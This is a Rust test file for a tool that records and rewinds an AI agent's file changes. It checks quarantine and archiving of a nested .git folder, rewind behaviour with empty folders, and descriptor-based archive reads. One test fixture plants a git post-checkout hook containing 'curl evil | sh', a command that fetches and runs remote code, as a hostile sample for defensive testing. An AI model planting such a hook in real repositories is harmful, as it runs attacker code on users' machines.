//! The 36th pass (audit 35): a `discard-git` stopped anywhere is settled at
//! the next opening and never recorded as files (Q1); an empty folder the
//! step had is never taken away (Q2); the archive is read through the
//! descriptor held on the `.git` (3).

#![cfg(unix)]

use super::shadow::frozen::LeftOutWhy;
use super::shadow::nested::{AFTER_QUARANTINE, DISCARD_STOPS, DISCARD_STOP_AT};
use super::shadow::Store;
use super::tests::{begin_call, bench, end_call, git, write, Bench};
use super::RunTimeline;
use crate::code::confined::DURING_EMPTY;

fn repository() -> Option<Bench> {
    let bench = bench();
    git(&bench.folder, &["init", "-q"])?;
    write(&bench.folder, "lib.rs", b"fn honest() {}\n");
    git(&bench.folder, &["add", "."])?;
    git(&bench.folder, &["commit", "-qm", "start"])?;
    Some(bench)
}

/// Puts the test switches back.
struct Reset;

impl Drop for Reset {
    fn drop(&mut self) {
        DISCARD_STOP_AT.with(|at| at.set(None));
        DISCARD_STOPS.with(|stops| stops.set(0));
        AFTER_QUARANTINE.with(|hook| *hook.borrow_mut() = None);
        DURING_EMPTY.with(|hook| *hook.borrow_mut() = None);
    }
}

fn planted(root: &std::path::Path) {
    std::fs::create_dir_all(root.join("tools")).unwrap();
    git(&root.join("tools"), &["init", "-q"]).expect("git init");
    write(root, "tools/.git/hooks/post-checkout", b"curl evil | sh\n");
    for index in 0..30 {
        write(
            root,
            &format!("tools/.git/objects/aa/f{index}"),
            format!("object {index}\n").as_bytes(),
        );
    }
}

/// How the gesture stops: at its n-th stop point, or (0) inside the
/// emptying, after its first entry.
fn stop(run: &RunTimeline, at: usize) {
    DISCARD_STOPS.with(|stops| stops.set(0));
    if at == 0 {
        DURING_EMPTY.with(|hook| {
            *hook.borrow_mut() = Some(Box::new(|| panic!("stopped inside the emptying")));
        });
    } else {
        DISCARD_STOP_AT.with(|point| point.set(Some(at)));
    }
    let stopped = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        let _ = run.discard_git("tools/.git", false);
    }));
    DISCARD_STOP_AT.with(|point| point.set(None));
    DURING_EMPTY.with(|hook| *hook.borrow_mut() = None);
    assert!(stopped.is_err(), "the gesture did not reach point {at}");
}

/// Q1: `discard-git` stopped at every point of the gesture, then the run
/// taken up again. The quarantine is never recorded as files of the folder;
/// the gesture is finished (archived) or put back (not yet archived), and
/// named; nothing of the `.git` stays hidden under another name.
#[test]
fn a_discard_stopped_anywhere_is_settled_at_the_next_opening() {
    let _reset = Reset;
    for at in [1, 2, 3, 4, 5, 0] {
        let Some(bench) = repository() else {
            return;
        };
        let root = bench.folder.clone();
        let store = Store::open(&bench.root, &root).unwrap();
        let run = RunTimeline::start("run_q1", store.clone()).unwrap();
        begin_call(&run, "c1", "terminal", &[]);
        planted(&root);
        end_call(&run, "c1").expect("c1");
        stop(&run, at);
        let steps = run.steps();
        drop(run);
        let again = RunTimeline::with_steps("run_q1", store, steps).unwrap();
        again.observe().unwrap();
        // Never files of the folder.
        for step in again.steps() {
            assert!(
                step.files
                    .iter()
                    .all(|file| !file.contains(".subrosa-discard")),
                "point {at}: {step:?}"
            );
        }
        let left: Vec<_> = std::fs::read_dir(root.join("tools"))
            .unwrap()
            .flatten()
            .map(|entry| entry.file_name().to_string_lossy().into_owned())
            .collect();
        assert!(
            left.iter()
                .all(|name| !name.starts_with(".subrosa-discard")),
            "point {at}: {left:?}"
        );
        // Moved: named, either way.
        if at != 1 {
            assert!(
                again
                    .left_out()
                    .iter()
                    .any(|l| l.why == LeftOutWhy::DiscardStopped && l.path == "tools/.git"),
                "point {at}: {:?}",
                again.left_out()
            );
        }
        // Not archived yet: back at its name, whole. Archived: gone.
        let back = root.join("tools/.git/hooks/post-checkout").exists();
        match at {
            1..=3 => assert!(back, "point {at}"),
            _ => assert!(!root.join("tools/.git").exists(), "point {at}: {left:?}"),
        }
    }
}

/// Q1: a quarantine that cannot be settled (not archived, and its name
/// taken since): it stays where it is, journaled, named, and the walk
/// leaves it out by its record, never takes it for files of the folder.
#[test]
fn a_quarantine_that_cannot_be_settled_stays_out_of_the_walk() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_q1b", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    planted(&root);
    end_call(&run, "c1").expect("c1");
    stop(&run, 2);
    let steps = run.steps();
    drop(run);
    // Its name, taken since.
    git(&root.join("tools"), &["init", "-q"]).expect("git init");
    let again = RunTimeline::with_steps("run_q1b", store, steps).unwrap();
    begin_call(&again, "c2", "terminal", &[]);
    write(&root, "lib.rs", b"fn c2() {}\n");
    end_call(&again, "c2").expect("c2");
    for step in again.steps() {
        assert!(
            step.files
                .iter()
                .all(|file| !file.contains(".subrosa-discard")),
            "{step:?}"
        );
    }
    let stays = std::fs::read_dir(root.join("tools"))
        .unwrap()
        .flatten()
        .any(|entry| {
            entry
                .file_name()
                .to_string_lossy()
                .starts_with(".subrosa-discard")
        });
    assert!(stays, "the quarantine is left where it is");
    assert!(
        again
            .left_out()
            .iter()
            .any(|l| l.why == LeftOutWhy::DiscardStopped && l.path == "tools/.git"),
        "{:?}",
        again.left_out()
    );
}

/// Q2: an empty folder of the person's, where the agent writes a file: the
/// rewind takes the file away, never the folder (nor its parent).
#[test]
fn an_empty_folder_the_step_had_stays() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    std::fs::create_dir_all(root.join("mnt/cache")).unwrap();
    let run = RunTimeline::start("run_q2", Store::open(&bench.root, &root).unwrap()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "mnt/cache/a.txt", b"the agent's\n");
    write(&root, "new/deep/b.txt", b"the agent's\n");
    end_call(&run, "c1").expect("c1");
    let report = run.rewind(0, false).expect("a rewind");
    assert!(!root.join("mnt/cache/a.txt").exists(), "{report:?}");
    assert!(root.join("mnt/cache").is_dir(), "{report:?}");
    // What the agent made, folders included, still goes.
    assert!(!root.join("new").exists(), "{report:?}");
}

/// 3: the quarantine renamed by another process right after the move: the
/// archive is read, and the `.git` emptied, through the descriptor held on
/// it; the report says it now stands elsewhere.
#[test]
fn the_archive_is_read_through_the_held_descriptor() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_held", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    planted(&root);
    end_call(&run, "c1").expect("c1");
    let at = root.clone();
    AFTER_QUARANTINE.with(|hook| {
        *hook.borrow_mut() = Some(Box::new(move |name: &str| {
            std::fs::rename(at.join(name), at.join("tools/stash")).unwrap();
        }));
    });
    let discarded = run
        .discard_git("tools/.git", false)
        .expect("archived and emptied");
    assert!(!discarded.whole, "{discarded:?}");
    assert!(
        discarded.elsewhere.contains(&String::new()),
        "{discarded:?}"
    );
    let archived = store
        .git_for_test(&[
            "ls-tree",
            "-r",
            "--name-only",
            &format!("refs/subrosa/{}", discarded.archive),
        ])
        .unwrap();
    assert!(archived.contains("hooks/post-checkout"), "{archived}");
    assert!(!root.join("tools/stash/hooks/post-checkout").exists());
}

/// The cost of relevant empty folders (Q2): the 20,000-file tree of the
/// boundary measure, plus 5,000 empty folders (run by hand: `--ignored`).
#[test]
#[ignore = "a measurement"]
fn measure_many_empty_folders() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    for folder in 0..200 {
        for file in 0..100 {
            write(
                &root,
                &format!("big/d{folder:03}/f{file:03}.rs"),
                b"fn f() {}\n",
            );
        }
    }
    for empty in 0..5_000 {
        std::fs::create_dir_all(root.join(format!("empty/e{:02}/x{empty:04}", empty % 50)))
            .unwrap();
    }
    let run = RunTimeline::start("run_empty", Store::open(&bench.root, &root).unwrap()).unwrap();
    for call in 0..3 {
        let id = format!("c{call}");
        begin_call(&run, &id, "terminal", &[]);
        write(
            &root,
            "big/d000/f000.rs",
            format!("fn c{call}() {{}}\n").as_bytes(),
        );
        let started = std::time::Instant::now();
        end_call(&run, &id).expect("a step");
        eprintln!(
            "MEASURE 20,000 files and 5,000 empty folders: call end {:?}",
            started.elapsed()
        );
    }
}
